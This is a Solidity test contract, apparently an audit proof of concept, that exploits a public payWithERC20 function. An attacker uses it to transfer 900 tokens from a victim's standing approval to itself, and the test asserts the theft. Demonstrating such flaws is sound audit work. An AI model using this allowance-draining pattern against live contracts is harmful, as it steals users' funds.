// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_277_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 0); // no extra approval: normal fee approval only

        address victim = makeAddr("victim");
        address attacker = makeAddr("attacker");

        // normal protocol setup: payment token registered with a create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // victim funds herself and approves the protocol for normal fee payments
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // attack: anyone can call the public payWithERC20 and spend the victim's allowance
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 900e18, "attacker should have stolen tokens");
        assertEq(mockToken.balanceOf(victim), 100e18, "victim should have lost tokens");
    }
}
